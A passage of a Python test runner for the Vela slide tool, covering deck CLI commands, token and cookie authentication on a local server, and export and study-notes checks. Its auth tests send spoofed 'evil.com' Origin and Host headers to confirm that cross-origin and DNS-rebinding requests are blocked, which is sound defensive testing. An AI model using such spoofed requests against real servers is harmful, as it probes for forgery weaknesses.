            with open(deck_path, encoding="utf-8") as f:
                content = f.read()
            if "rgba(37,99,235,0.15)" in content and "#3b82f6" not in content:
                ok("replace-text cascades hex to rgba values")
            elif "#2563eb" in content:
                ok("replace-text replaces hex (rgba cascade partial)")
            else:
                fail("replace-text rgba cascade", "hex not replaced")
        else:
            fail("replace-text rgba cascade", r.stderr)

        # Revert
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── extract-text includes lane/module titles ──
        r = run_vela("deck", "extract-text", deck_path, texts_path)
        if r.returncode == 0:
            texts_full = json.load(open(texts_path, encoding="utf-8"))
            has_lane = any(k.startswith("l") and k.endswith(".title") for k in texts_full)
            has_module = any(".m" in k and k.endswith(".title") for k in texts_full)
            if has_lane and has_module:
                ok("extract-text includes lane and module titles")
            else:
                fail("extract-text lane/module titles", f"lane={has_lane} module={has_module}")
        else:
            fail("extract-text lane/module", r.stderr)

        # ── deck stats detects block overflow ──
        overflow_deck = copy.deepcopy(test_deck)
        overflow_deck["lanes"][0]["items"][0]["slides"][0]["blocks"] = [
            {"type": "text", "text": f"Block {i}"} for i in range(9)
        ]
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(overflow_deck, f, ensure_ascii=False)
        r = run_vela("deck", "stats", deck_path)
        if r.returncode == 0 and "overflow" in r.stdout.lower():
            ok("deck stats detects block overflow (>7 blocks)")
        else:
            fail("deck stats overflow", r.stdout[:200])

        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── slide view ──
        r = run_vela("slide", "view", deck_path, "1")
        if r.returncode == 0 and "SECTION" in r.stdout:
            ok("slide view shows slide content")
        else:
            fail("slide view", r.stdout[:200])

        # ── slide view --raw (JSON output) ──
        r = run_vela("slide", "view", deck_path, "1", "--raw")
        if r.returncode == 0:
            try:
                raw = json.loads(r.stdout)
                if "blocks" in raw:
                    ok("slide view --raw returns valid JSON with blocks")
                else:
                    fail("slide view --raw blocks", r.stdout[:200])
            except json.JSONDecodeError:
                fail("slide view --raw JSON", "not valid JSON")
        else:
            fail("slide view --raw", r.stderr)

        # ── slide remove ──
        r = run_vela("slide", "remove", deck_path, "5")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                removed_deck = json.load(f)
            slide_count = sum(len(it.get("slides", [])) for l in removed_deck["lanes"] for it in l["items"])
            if slide_count == 4:
                ok("slide remove reduces slide count (5→4)")
            else:
                fail("slide remove count", f"expected 4, got {slide_count}")
        else:
            fail("slide remove", r.stderr)

        # Reset
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── slide duplicate ──
        r = run_vela("slide", "duplicate", deck_path, "1")
        if r.returncode == 0:
            with open(deck_path, encoding="utf-8") as f:
                duped = json.load(f)
            slide_count = sum(len(it.get("slides", [])) for l in duped["lanes"] for it in l["items"])
            if slide_count == 6:
                ok("slide duplicate increases slide count (5→6)")
            else:
                fail("slide duplicate count", f"expected 6, got {slide_count}")
        else:
            fail("slide duplicate", r.stderr)

        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── slide move ──
        r = run_vela("slide", "move", deck_path, "1", "3")
        if r.returncode == 0:
            ok("slide move executes successfully")
        else:
            fail("slide move", r.stderr)

        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(test_deck, f, ensure_ascii=False)

        # ── sync-skill-docs.py exists ──
        sync_script = os.path.join(DEV_SCRIPTS, "sync-skill-docs.py")
        if os.path.exists(sync_script):
            r = subprocess.run([sys.executable, sync_script], capture_output=True, text=True, cwd=REPO_ROOT)
            if r.returncode == 0 and "Preview" in r.stdout or "CLI Quick Reference" in r.stdout:
                ok("sync-skill-docs.py generates CLI reference")
            else:
                fail("sync-skill-docs.py", r.stdout[:200] + r.stderr[:200])
        else:
            fail("sync-skill-docs.py exists")

    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)

    # Standalone CLI exit-code suite (untested subcommands + exact exit-code
    # values + the _safe_resolve traversal guard). Runs as its own subprocess
    # and folds its pass/fail tally in, same as the node .cjs suites above.
    r = subprocess.run([sys.executable, os.path.join(REPO_ROOT, "tests", "test_cli.py")],
                       capture_output=True, text=True)
    m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
    if r.returncode == 0 and m and int(m.group(2)) == 0:
        ok(f"CLI exit-code suite ({m.group(1)} checks)")
    else:
        fail("CLI exit-code suite (tests/test_cli.py)", (r.stdout + r.stderr)[-400:])


# ━━━ Main ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

# ━━━ Serve Auth Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_serve_auth():
    """Test token authentication for serve.py using a live server."""
    print("\n── Serve Auth Tests ──")

    try:
        from urllib.request import urlopen, Request
        from urllib.error import HTTPError, URLError
    except ImportError:
        fail("urllib available")
        return

    TOKEN = "test-auth-token-xyz789"
    PORT = 3099  # unlikely to conflict
    SERVE_PY = os.path.join(DEV_SCRIPTS, "serve.py")
    STARTER = os.path.join(EXAMPLES, "vela-demo.vela")

    # Create a temp .vela file for folder-mode tests (server only lists .vela files)
    import shutil
    VELA_DECK = os.path.join(EXAMPLES, "test-auth.vela")
    shutil.copy2(STARTER, VELA_DECK)

    def http_get(path, headers=None, follow_redirects=False):
        """Make HTTP request, return (status_code, headers_dict, body)."""
        url = f"http://localhost:{PORT}{path}"
        req = Request(url, headers=headers or {})
        try:
            if follow_redirects:
                resp = urlopen(req, timeout=5)
            else:
                # Use low-level to capture redirects
                import urllib.request
                class NoRedirect(urllib.request.HTTPRedirectHandler):
                    def redirect_request(self, req, fp, code, msg, headers, newurl):
                        raise HTTPError(newurl, code, msg, headers, fp)
                opener = urllib.request.build_opener(NoRedirect)
                resp = opener.open(req, timeout=5)
            return resp.status, dict(resp.headers), resp.read()
        except HTTPError as e:
            return e.code, dict(e.headers) if hasattr(e, 'headers') else {}, e.read() if hasattr(e, 'read') else b""

    def http_post(path, data=b"{}", headers=None):
        """Make HTTP POST request."""
        url = f"http://localhost:{PORT}{path}"
        h = {"Content-Type": "application/json"}
        h.update(headers or {})
        req = Request(url, data=data, headers=h, method="POST")
        try:
            import urllib.request
            class NoRedirect(urllib.request.HTTPRedirectHandler):
                def redirect_request(self, req, fp, code, msg, headers, newurl):
                    raise HTTPError(newurl, code, msg, headers, fp)
            opener = urllib.request.build_opener(NoRedirect)
            resp = opener.open(req, timeout=5)
            return resp.status, dict(resp.headers), resp.read()
        except HTTPError as e:
            return e.code, dict(e.headers) if hasattr(e, 'headers') else {}, e.read() if hasattr(e, 'read') else b""

    # ── Start server ──
    proc = subprocess.Popen(
        [sys.executable, SERVE_PY, STARTER, "--no-open", "--port", str(PORT),
         "--channel-port", "0", "--token", TOKEN],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE,
    )

    # Wait for server to be ready
    ready = False
    for _ in range(20):
        time.sleep(0.3)
        try:
            http_get("/")
            ready = True
            break
        except (ConnectionRefusedError, URLError, OSError):
            continue

    if not ready:
        fail("serve.py starts and listens")
        proc.kill()
        return

    ok("serve.py starts with --token flag")

    try:
        # ── 1. Unauthenticated requests are rejected ──
        code, _, _ = http_get("/")
        if code == 401:
            ok("GET / without auth → 401")
        else:
            fail("GET / without auth", f"expected 401, got {code}")

        code, _, _ = http_get("/api/decks")
        if code == 401:
            ok("GET /api/decks without auth → 401")
        else:
            fail("GET /api/decks without auth", f"expected 401, got {code}")

        code, _, _ = http_post("/save/test-auth.vela")
        if code == 401:
            ok("POST /save/<deck> without auth → 401")
        else:
            fail("POST /save/<deck> without auth", f"expected 401, got {code}")

        code, _, _ = http_get("/poll/test-auth.vela?v=0")
        if code == 401:
            ok("GET /poll/<deck> without auth → 401")
        else:
            fail("GET /poll/<deck> without auth", f"expected 401, got {code}")

        # ── 2. Wrong token → 403 ──
        code, _, _ = http_get("/?token=wrong-token")
        if code == 403:
            ok("GET /?token=wrong → 403")
        else:
            fail("GET /?token=wrong", f"expected 403, got {code}")

        # ── 3. Correct token → 302 redirect + cookie ──
        code, hdrs, _ = http_get(f"/?token={TOKEN}")
        if code == 302:
            ok("GET /?token=correct → 302 redirect")
        else:
            fail("GET /?token=correct redirect", f"expected 302, got {code}")

        location = hdrs.get("Location", hdrs.get("location", ""))
        if location == "/":
            ok("Redirect strips token from URL (Location: /)")
        else:
            fail("Redirect Location", f"expected '/', got {location!r}")

        set_cookie = hdrs.get("Set-Cookie", hdrs.get("set-cookie", ""))
        if "vela_session=" in set_cookie:
            ok("Redirect sets vela_session cookie")
        else:
            fail("Set-Cookie header", f"got {set_cookie!r}")

        if "HttpOnly" in set_cookie:
            ok("Cookie has HttpOnly flag")
        else:
            fail("Cookie HttpOnly flag")

        if "SameSite=Strict" in set_cookie:
            ok("Cookie has SameSite=Strict flag")
        else:
            fail("Cookie SameSite flag", f"got {set_cookie!r}")

        # ── 4. Cookie auth works ──
        session = set_cookie.split("vela_session=")[1].split(";")[0] if "vela_session=" in set_cookie else ""
        if session:
            code, _, body = http_get("/", headers={"Cookie": f"vela_session={session}"})
            if code == 200:
                ok("GET / with valid session cookie → 200")
            else:
                fail("Cookie auth", f"expected 200, got {code}")

        # ── 5. Invalid cookie → 401 ──
        code, _, _ = http_get("/", headers={"Cookie": "vela_session=fake-session-id"})
        if code == 401:
            ok("GET / with invalid cookie → 401")
        else:
            fail("Invalid cookie", f"expected 401, got {code}")

        # ── 6. Bearer auth works ──
        code, _, body = http_get("/", headers={"Authorization": f"Bearer {TOKEN}"})
        if code == 200:
            ok("GET / with Bearer token → 200")
        else:
            fail("Bearer auth", f"expected 200, got {code}")

        code, _, body = http_get("/api/decks", headers={"Authorization": f"Bearer {TOKEN}"})
        if code == 200:
            ok("GET /api/decks with Bearer → 200")
        else:
            fail("GET /api/decks Bearer", f"expected 200, got {code}")

        # ── 7. Wrong Bearer → 403 ──
        code, _, _ = http_get("/", headers={"Authorization": "Bearer wrong-token"})
        if code == 403:
            ok("GET / with wrong Bearer → 403")
        else:
            fail("Wrong Bearer", f"expected 403, got {code}")

        # ── 8. Non-Bearer auth header → falls through to 401 ──
        code, _, _ = http_get("/", headers={"Authorization": "Basic wrong-token"})
        if code == 401:
            ok("GET / with Basic auth header → 401 (not Bearer)")
        else:
            fail("Basic auth fallthrough", f"expected 401, got {code}")

        # ── 9. Token on subpath redirects to correct path ──
        code, hdrs, _ = http_get(f"/api/decks?token={TOKEN}")
        if code == 302:
            location = hdrs.get("Location", hdrs.get("location", ""))
            if location == "/api/decks":
                ok("Token on /api/decks redirects to /api/decks (strips token)")
            else:
                fail("Subpath redirect Location", f"expected '/api/decks', got {location!r}")
        else:
            fail("Subpath token redirect", f"expected 302, got {code}")

        # ── 10. Origin check blocks cross-origin POST ──
        code, _, _ = http_post("/save/test-auth.vela", headers={
            "Authorization": f"Bearer {TOKEN}",
            "Origin": "http://evil.com"
        })
        if code == 403:
            ok("POST /save/<deck> with evil Origin → 403")
        else:
            fail("Origin check", f"expected 403, got {code}")

        # ── 11. Origin check allows localhost ──
        code, _, _ = http_post("/save/test-auth.vela", headers={
            "Authorization": f"Bearer {TOKEN}",
            "Origin": f"http://localhost:{PORT}"
        })
        if code == 200:
            ok("POST /save/<deck> with localhost Origin → 200")
        else:
            fail("Origin localhost", f"expected 200, got {code}")

        # ── 12. No Origin header on POST is allowed (same-origin) ──
        code, _, _ = http_post("/save/test-auth.vela", headers={
            "Authorization": f"Bearer {TOKEN}",
        })
        if code == 200:
            ok("POST /save/<deck> without Origin header → 200 (same-origin)")
        else:
            fail("POST no Origin", f"expected 200, got {code}")

        # ── 13. Host header check still works (before auth) ──
        code, _, _ = http_get("/", headers={"Host": "evil.com", "Authorization": f"Bearer {TOKEN}"})
        if code == 403:
            ok("GET / with evil Host header → 403 (DNS rebinding protection)")
        else:
            fail("Host check", f"expected 403, got {code}")

        # ── 14. Empty token param → 401 (not 403) ──
        code, _, _ = http_get("/?token=")
        if code == 401:
            ok("GET /?token= (empty) → 401")
        else:
            fail("Empty token param", f"expected 401, got {code}")

        # ── 15. Bearer auth on POST /save/<deck> ──
        code, _, body = http_post("/save/test-auth.vela", headers={"Authorization": f"Bearer {TOKEN}"})
        if code == 200:
            ok("POST /save/<deck> with Bearer → 200")
        else:
            fail("Bearer POST /save/<deck>", f"expected 200, got {code}")

        # ── 16. Multiple session cookies (each token visit creates new session) ──
        code1, hdrs1, _ = http_get(f"/?token={TOKEN}")
        code2, hdrs2, _ = http_get(f"/?token={TOKEN}")
        s1 = hdrs1.get("Set-Cookie", "").split("vela_session=")[1].split(";")[0] if "vela_session=" in hdrs1.get("Set-Cookie", "") else ""
        s2 = hdrs2.get("Set-Cookie", "").split("vela_session=")[1].split(";")[0] if "vela_session=" in hdrs2.get("Set-Cookie", "") else ""
        if s1 and s2 and s1 != s2:
            ok("Each token visit creates unique session ID")
        else:
            fail("Unique session IDs", f"s1={s1!r}, s2={s2!r}")

        # Both sessions should work
        c1, _, _ = http_get("/", headers={"Cookie": f"vela_session={s1}"})
        c2, _, _ = http_get("/", headers={"Cookie": f"vela_session={s2}"})
        if c1 == 200 and c2 == 200:
            ok("Multiple concurrent sessions all valid")
        else:
            fail("Concurrent sessions", f"s1→{c1}, s2→{c2}")

    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()

    # ── Test --no-auth mode ──
    proc2 = subprocess.Popen(
        [sys.executable, SERVE_PY, STARTER, "--no-open", "--port", str(PORT),
         "--channel-port", "0", "--no-auth"],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE,
    )
    ready = False
    for _ in range(20):
        time.sleep(0.3)
        try:
            http_get("/")
            ready = True
            break
        except (ConnectionRefusedError, URLError, OSError):
            continue

    if not ready:
        fail("serve.py starts with --no-auth")
        proc2.kill()
        return

    try:
        code, _, _ = http_get("/")
        if code == 200:
            ok("--no-auth: GET / without auth → 200")
        else:
            fail("--no-auth GET /", f"expected 200, got {code}")

        code, _, _ = http_get("/api/decks")
        if code == 200:
            ok("--no-auth: GET /api/decks → 200")
        else:
            fail("--no-auth /api/decks", f"expected 200, got {code}")

        code, _, _ = http_post("/save/test-auth.vela")
        if code == 200:
            ok("--no-auth: POST /save/<deck> → 200")
        else:
            fail("--no-auth POST /save/<deck>", f"expected 200, got {code}")

    finally:
        proc2.terminate()
        try:
            proc2.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc2.kill()

    # ── Test VELA_TOKEN env var ──
    env = os.environ.copy()
    env["VELA_TOKEN"] = "env-token-abc"
    proc3 = subprocess.Popen(
        [sys.executable, SERVE_PY, STARTER, "--no-open", "--port", str(PORT),
         "--channel-port", "0"],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env,
    )
    ready = False
    for _ in range(20):
        time.sleep(0.3)
        try:
            http_get("/")
            ready = True
            break
        except (ConnectionRefusedError, URLError, OSError):
            continue

    if not ready:
        fail("serve.py starts with VELA_TOKEN env")
        proc3.kill()
        return

    try:
        code, _, _ = http_get("/", headers={"Authorization": "Bearer env-token-abc"})
        if code == 200:
            ok("VELA_TOKEN env var: Bearer with env token → 200")
        else:
            fail("VELA_TOKEN env", f"expected 200, got {code}")

        code, _, _ = http_get("/", headers={"Authorization": "Bearer wrong"})
        if code == 403:
            ok("VELA_TOKEN env var: wrong token → 403")
        else:
            fail("VELA_TOKEN wrong", f"expected 403, got {code}")

        # ── Test runtime info file (.vela.env) — must check while server is running ──
        runtime_file = os.path.join(os.getcwd(), ".vela.env")
        if os.path.exists(runtime_file):
            try:
                with open(runtime_file, encoding="utf-8") as f:
                    info = json.load(f)
                if "pid" in info and "port" in info and "host" in info and "mode" in info:
                    ok("Runtime .vela.env has pid, port, host, mode fields")
                else:
                    fail("Runtime file fields", f"keys={list(info.keys())}")
                # The discovery file is written with a mode that is a no-op on
                # Windows and on WSL drvfs, so it must never carry a secret.
                if "token" not in info:
                    ok("Runtime .vela.env carries no auth token")
                else:
                    fail("Runtime file leaks the auth token")
            except json.JSONDecodeError:
                fail("Runtime .vela.env is valid JSON")
        else:
            fail("Runtime .vela.env exists")

    finally:
        proc3.terminate()
        try:
            proc3.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc3.kill()

    # Clean up temp .vela file
    if os.path.exists(VELA_DECK):
        os.unlink(VELA_DECK)

    # ── Static code checks for auth (serve.py source) ──
    with open(os.path.join(DEV_SCRIPTS, "serve.py"), encoding="utf-8") as _f:
        serve_src = _f.read()

    if "hmac.compare_digest" in serve_src:
        ok("Token comparison uses hmac.compare_digest (timing-safe)")
    else:
        fail("Timing-safe comparison")

    if "secrets.token_urlsafe" in serve_src:
        ok("Token generation uses secrets.token_urlsafe (CSPRNG)")
    else:
        fail("CSPRNG token generation")

    if "httponly" in serve_src.lower():
        ok("Session cookie has HttpOnly flag in source")
    else:
        fail("HttpOnly in source")

    if "samesite" in serve_src.lower():
        ok("Session cookie has SameSite flag in source")
    else:
        fail("SameSite in source")

    if "_check_origin" in serve_src:
        ok("Origin header check method exists")
    else:
        fail("Origin check method")

    if "_check_auth" in serve_src and "_check_host" in serve_src:
        ok("Both auth and host checks exist in handler")
    else:
        fail("Auth+host checks")

    if "--no-auth" in serve_src:
        ok("--no-auth CLI flag supported")
    else:
        fail("--no-auth flag")

    if "VELA_TOKEN" in serve_src:
        ok("VELA_TOKEN env var supported")
    else:
        fail("VELA_TOKEN env var")

    if "0o600" in serve_src:
        ok("Runtime file created with 0o600 permissions")
    else:
        fail("Runtime file permissions")


def run_server_tests():
    """Run test_serve.py (unittest-based server tests)."""
    print("\n── Server Tests (test_serve.py) ──")
    result = subprocess.run(
        [sys.executable, "-m", "unittest", "tests.test_serve", "-v"],
        cwd=REPO_ROOT, capture_output=True, text=True
    )
    # unittest prints to stderr
    output = result.stderr or result.stdout
    # Count results
    srv_passed = len(re.findall(r'\.\.\. ok$', output, re.MULTILINE))
    srv_failed = len(re.findall(r'\.\.\. FAIL$', output, re.MULTILINE))
    srv_errors = len(re.findall(r'\.\.\. ERROR$', output, re.MULTILINE))
    if result.returncode == 0:
        print(f"  ✅ {srv_passed} server tests passed")
    else:
        print(output)
        print(f"  ❌ Server tests: {srv_passed} passed, {srv_failed + srv_errors} failed")
    return result.returncode

def run_concat_sync():
    """Verify concat.py produces a template identical to the committed one."""
    print("\n── Template Sync Check ──")
    original = os.path.join(REPO_ROOT, "skills", "vela-slides", "app", "vela.jsx")
    with open(original, "r", encoding="utf-8") as f:
        before = f.read()
    subprocess.run(
        [sys.executable, os.path.join(DEV_SCRIPTS, "concat.py")],
        capture_output=True, text=True
    )
    with open(original, "r", encoding="utf-8") as f:
        after = f.read()
    if before == after:
        print("  ✅ Template in sync with parts")
        return 0
    else:
        print("  ❌ vela.jsx is out of sync with parts! Run: python3 tools/vela-dev/scripts/concat.py")
        return 1

def run_e2e_tests():
    """Run e2e UI tests (test_review_ui.cjs via Node)."""
    print("\n── E2E UI Tests (test_review_ui.cjs) ──")
    test_script = os.path.join(REPO_ROOT, "tests", "test_review_ui.cjs")
    if not os.path.exists(test_script):
        print("  ⚠️  test_review_ui.cjs not found, skipping")
        return 0
    # Check if node is available
    try:
        subprocess.run(["node", "--version"], capture_output=True, check=True)
    except (FileNotFoundError, subprocess.CalledProcessError):
        print("  ⚠️  Node.js not available, skipping e2e tests")
        return 0
    # Check required node_modules deps before running
    node_modules = os.path.join(REPO_ROOT, "node_modules")
    missing_deps = []
    for dep in ("react", "react-dom", "@babel/standalone", "lucide-react"):
        dep_path = os.path.join(node_modules, *dep.split("/"))
        if not os.path.isdir(dep_path):
            missing_deps.append(dep)
    if missing_deps:
        print(f"  ⚠️  Missing node deps: {', '.join(missing_deps)} — skipping e2e tests")
        print(f"  Run first: npm install react react-dom @babel/standalone lucide-react")
        return 0

    # Run the test — it resolves Playwright internally (local or global pnpm)
    try:
        result = subprocess.run(
            ["node", test_script],
            cwd=REPO_ROOT, capture_output=True, text=True, timeout=180
        )
    except subprocess.TimeoutExpired:
        print("  ❌ E2E tests timed out (180s)")
        return 1

    output = result.stdout + result.stderr
    if "Playwright not found" in output:
        print("  ⚠️  Playwright not installed, skipping e2e tests")
        print("  Install: pnpm add -g playwright && playwright install chromium")
        return 0

    print(result.stdout)
    if result.stderr and result.returncode != 0:
        print(result.stderr)
    if result.returncode == 0:
        e2e_passed = re.search(r'(\d+)\s+passed', result.stdout)
        count = e2e_passed.group(1) if e2e_passed else "?"
        print(f"  ✅ {count} e2e tests passed")
    else:
        print(f"  ❌ E2E tests failed (exit code {result.returncode})")
    return result.returncode


def run_pptx_e2e_tests():
    """Run the native PowerPoint (.pptx) export e2e test (test_pptx_export.cjs).

    Drives the real export UI via the offline render + Playwright, then verifies
    the produced .pptx structurally in Node. If Playwright/Chromium is unavailable
    the Node harness prints 'PPTX-SKIP: ...' and exits 0 — treated as a soft-skip.
    After the Node harness succeeds, an OPTIONAL python-pptx read-back runs extra
    semantic assertions; it skips cleanly (does not fail the gate) when python-pptx
    is not installed. This suite must never hard-fail CI on a missing optional dep.
    """
    print("\n── PPTX Export E2E Tests (test_pptx_export.cjs) ──")
    test_script = os.path.join(REPO_ROOT, "tests", "test_pptx_export.cjs")
    if not os.path.exists(test_script):
        print("  ⚠️  test_pptx_export.cjs not found, skipping")
        return 0
    try:
        subprocess.run(["node", "--version"], capture_output=True, check=True)
    except (FileNotFoundError, subprocess.CalledProcessError):
        print("  ⚠️  Node.js not available, skipping pptx e2e tests")
        return 0

    # Fixed path so the python-pptx read-back below can find the produced deck.
    import tempfile
    out_pptx = os.path.join(tempfile.gettempdir(), "vela-pptx-export", "tech-talk.pptx")

    try:
        result = subprocess.run(
            ["node", test_script, "--out", out_pptx],
            cwd=REPO_ROOT, capture_output=True, text=True, timeout=300
        )
    except subprocess.TimeoutExpired:
        print("  ❌ PPTX e2e tests timed out (300s)")
        return 1

    output = result.stdout + result.stderr
    if "PPTX-SKIP" in output or "Playwright not found" in output:
        reason = next((l for l in output.splitlines() if "PPTX-SKIP" in l), "Playwright not installed")
        print(f"  ⚠️  {reason.strip()} — skipping pptx e2e tests")
        return 0

    print(result.stdout)
    if result.stderr and result.returncode != 0:
        print(result.stderr)

    if result.returncode == 0:
        m = re.search(r'(\d+)\s+passed', result.stdout)
        print(f"  ✅ {m.group(1) if m else '?'} pptx e2e assertions passed")
    else:
        print(f"  ❌ PPTX e2e tests failed (exit code {result.returncode})")
        return result.returncode

    # ── Optional python-pptx read-back (graceful skip if the dep is absent) ──
    if os.path.exists(out_pptx):
        try:
            from pptx import Presentation
            from pptx.enum.shapes import MSO_SHAPE_TYPE
        except ImportError:
            print("  ⚠️  python-pptx not installed, skipping read-back assertions")
            return 0
        try:
            prs = Presentation(out_pptx)
            n_text = n_auto = n_pic = n_tbl = 0
            for slide in prs.slides:
                for sh in slide.shapes:
                    if sh.has_text_frame and sh.text_frame.text.strip():
                        n_text += 1
                    if sh.shape_type == MSO_SHAPE_TYPE.AUTO_SHAPE:
                        n_auto += 1
                    if sh.shape_type == MSO_SHAPE_TYPE.PICTURE:
                        n_pic += 1
                    if getattr(sh, "has_table", False):
                        n_tbl += 1
            print(f"  ℹ️  python-pptx read-back: {len(prs.slides)} slides · "
                  f"{n_text} text boxes · {n_auto} autoshapes · {n_pic} pictures · {n_tbl} tables")
            rb_fail = 0
            if len(prs.slides) < 5:
                print("  ❌ read-back: fewer than 5 slides"); rb_fail = 1
            if n_text < 1:
                print("  ❌ read-back: no editable text boxes (export would be non-editable)"); rb_fail = 1
            if n_auto < 1:
                print("  ❌ read-back: no native autoshapes"); rb_fail = 1
            if n_tbl < 1:
                print("  ❌ read-back: no native table"); rb_fail = 1
            if rb_fail:
                return 1
            print("  ✅ python-pptx read-back assertions passed")
        except Exception as e:
            print(f"  ❌ python-pptx read-back error: {e}")
            return 1
    return 0


# ━━━ Offline Study Notes (v12.32) Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_study_notes():
    print("\n── Study Notes (v12.32) Tests ──")

    # Imports needed for round-trip tests
    sys.path.insert(0, SCRIPTS)
    try:
        from vela import expand_deck, compact_deck, turbo_deck, unturbo_deck, _SK, _SK_REV
    except Exception as e:
        fail("Import vela.py helpers", str(e))
        return

    # 1. Compact short key registered
    if _SK.get("sN") == "studyNotes" and _SK_REV.get("studyNotes") == "sN":
        ok("_SK short key sN ↔ studyNotes")
    else:
        fail("_SK short key sN ↔ studyNotes", f"_SK.get('sN')={_SK.get('sN')}")

    # Build a minimal full deck with studyNotes on slide 0
    def minimal_deck():
        return {
            "deckTitle": "Study Notes Test",
            "lanes": [{
                "title": "Main",
                "items": [{
                    "title": "Topic",
                    "status": "done",
                    "slides": [
                        {
                            "title": "Intro",
                            "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
                            "duration": 60,
                            "blocks": [{"type": "heading", "text": "Hello", "size": "2xl"}],
                            "studyNotes": {
                                "text": "An **agent** is a goal-driven loop. See [ReAct](https://arxiv.org/abs/2210.03629) or [what an agent is](#agent). Use #3b82f6 for the accent color.",
                                "diagram": "<svg viewBox='0 0 10 10' xmlns='http://www.w3.org/2000/svg'><rect x='1' y='1' width='8' height='8' fill='#3b82f6'/></svg>",
                                "questions": ["Why does this matter?", "When would it fail?"],
                                "glossary": {
                                    "agent": {"definition": "A goal-driven loop.", "url": "https://example.com/a"}
                                }
                            }
                        },
                        {
                            "title": "No notes",
                            "bg": "#0f172a", "color": "#e2e8f0", "accent": "#3b82f6",
                            "duration": 30,
                            "blocks": [{"type": "text", "text": "plain"}]
                        }
                    ]
                }]
            }]
        }

    deck = minimal_deck()

    # 2. validate.py accepts the deck
    tmpdir = tempfile.mkdtemp()
    try:
        deck_path = os.path.join(tmpdir, "sn.vela")
        with open(deck_path, "w", encoding="utf-8") as f:
            json.dump(deck, f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), deck_path],
                           capture_output=True, text=True)
        if r.returncode == 0:
            ok("validate.py accepts valid studyNotes")
        else:
            fail("validate.py accepts valid studyNotes", r.stdout + r.stderr)

        # 3. validate.py rejects studyNotes missing required text
        bad = minimal_deck()
        bad["lanes"][0]["items"][0]["slides"][0]["studyNotes"] = {"questions": ["?"]}
        bad_path = os.path.join(tmpdir, "bad.vela")
        with open(bad_path, "w", encoding="utf-8") as f:
            json.dump(bad, f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), bad_path],
                           capture_output=True, text=True)
        if r.returncode != 0 and "studyNotes.text is required" in (r.stdout + r.stderr):
            ok("validate.py rejects missing studyNotes.text")
        else:
            fail("validate.py rejects missing studyNotes.text", r.stdout + r.stderr)

        # 4. validate.py rejects non-dict studyNotes
        bad2 = minimal_deck()
        bad2["lanes"][0]["items"][0]["slides"][0]["studyNotes"] = "just a string"
        bad2_path = os.path.join(tmpdir, "bad2.vela")
        with open(bad2_path, "w", encoding="utf-8") as f:
            json.dump(bad2, f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), bad2_path],
                           capture_output=True, text=True)
        if r.returncode != 0 and "studyNotes must be an object" in (r.stdout + r.stderr):
            ok("validate.py rejects non-dict studyNotes")
        else:
            fail("validate.py rejects non-dict studyNotes", r.stdout + r.stderr)

        # 5. validate.py rejects non-array questions
        bad3 = minimal_deck()
        bad3["lanes"][0]["items"][0]["slides"][0]["studyNotes"]["questions"] = "one, two"
        bad3_path = os.path.join(tmpdir, "bad3.vela")
        with open(bad3_path, "w", encoding="utf-8") as f:
            json.dump(bad3, f)
        r = subprocess.run([sys.executable, os.path.join(SCRIPTS, "validate.py"), bad3_path],
                           capture_output=True, text=True)
        if r.returncode != 0 and "studyNotes.questions must be an array" in (r.stdout + r.stderr):
            ok("validate.py rejects non-array studyNotes.questions")
        else:
            fail("validate.py rejects non-array studyNotes.questions", r.stdout + r.stderr)
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)

    # 6. Compact round-trip: full → compact → expand → equal studyNotes
    deck = minimal_deck()
    compact = compact_deck(copy.deepcopy(deck))
    sn_in_compact = None
    if isinstance(compact.get("S"), list) and compact["S"]:
        sn_in_compact = compact["S"][0].get("sN")
    if sn_in_compact is not None:
        ok("compact_deck emits 'sN' short key for studyNotes")
    else:
        fail("compact_deck emits 'sN' short key", f"got keys: {list(compact.get('S',[{}])[0].keys())}")

    # Color-alias collision guard: the literal "#3b82f6" inside studyNotes.text must survive the palette-alias step
    if sn_in_compact and "#3b82f6" in sn_in_compact.get("text", ""):
        ok("compact_deck preserves literal hex codes inside studyNotes.text")
    else:
        fail("compact_deck preserves literal hex codes inside studyNotes.text",
             f"text after compact: {sn_in_compact.get('text', '') if sn_in_compact else None!r}")

    # Round-trip back to full and compare
    expanded = expand_deck(copy.deepcopy(compact))
    sn_round = expanded.get("lanes", [{}])[0].get("items", [{}])[0].get("slides", [{}])[0].get("studyNotes")
    if sn_round and sn_round.get("text") == deck["lanes"][0]["items"][0]["slides"][0]["studyNotes"]["text"]:
        ok("compact → expand round-trip preserves studyNotes.text verbatim")
    else:
        fail("compact → expand round-trip studyNotes.text",
             f"orig={deck['lanes'][0]['items'][0]['slides'][0]['studyNotes']['text']!r} got={sn_round.get('text') if sn_round else None!r}")
    if sn_round and sn_round.get("questions") == deck["lanes"][0]["items"][0]["slides"][0]["studyNotes"]["questions"]:
        ok("compact → expand round-trip preserves studyNotes.questions")
    else:
        fail("compact → expand round-trip studyNotes.questions")
    if sn_round and sn_round.get("glossary", {}).get("agent", {}).get("definition") == "A goal-driven loop.":
